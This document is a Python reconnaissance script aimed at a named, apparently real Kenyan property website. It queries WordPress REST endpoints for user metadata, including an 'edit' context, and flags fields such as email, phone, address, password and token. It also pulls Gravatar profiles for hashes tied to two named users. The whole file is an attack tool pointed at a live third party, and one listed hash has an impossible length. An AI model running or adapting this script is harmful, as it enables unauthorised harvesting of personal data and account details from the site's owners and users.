#!/usr/bin/env python3
"""
Extract user meta data and Gravatar information
"""

import requests
import json
import hashlib

class UserMetaExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        
    def extract_user_meta(self):
        """Extract user meta data"""
        
        # Try to access user meta endpoints
        meta_endpoints = [
            f"{self.base_url}/wp-json/wp/v2/users/1/meta",
            f"{self.base_url}/wp-json/wp/v2/users/10/meta",
            f"{self.base_url}/wp-json/wp/v2/users?context=edit",
        ]
        
        meta_data = []
        
        for endpoint in meta_endpoints:
            try:
                response = self.session.get(endpoint, timeout=5)
                if response.status_code == 200:
                    data = response.json()
                    meta_data.append(data)
                    print(f"[+] User meta found: {endpoint}")
                    
                    # Extract sensitive meta fields
                    sensitive_fields = ['_email', 'phone', 'address', 'pass', 'token']
                    if isinstance(data, list):
                        for item in data:
                            for field in sensitive_fields:
                                if field in str(item).lower():
                                    print(f"    [!] Sensitive field found: {field}")
                                    
            except Exception as e:
                pass
        
        return meta_data
    
    def extract_gravatar_data(self, email_hash):
        """Extract Gravatar data from hash"""
        
        url = f"https://www.gravatar.com/{email_hash}.json"
        
        try:
            response = self.session.get(url, timeout=5)
            if response.status_code == 200:
                data = response.json()
                print(f"[+] Gravatar data for {email_hash}")
                print(f"    Display Name: {data.get('entry', [{}])[0].get('displayName', 'Unknown')}")
                return data
        except:
            pass
        
        return None

# Execute extraction
extractor = UserMetaExtractor("https://www.tysons.co.ke/properties")
meta_data = extractor.extract_user_meta()

# Check for known user hashes
user_hashes = [
    "babc4d89153b58ec90426b1aa86cb92d",  # esanya
    "d51a1990700afc850550a4c649b66a717",  # tysonslimited
]

for hash_value in user_hashes:
    extractor.extract_gravatar_data(hash_value)

print(f"\n[+] Total Meta Records Found: {len(meta_data)}")
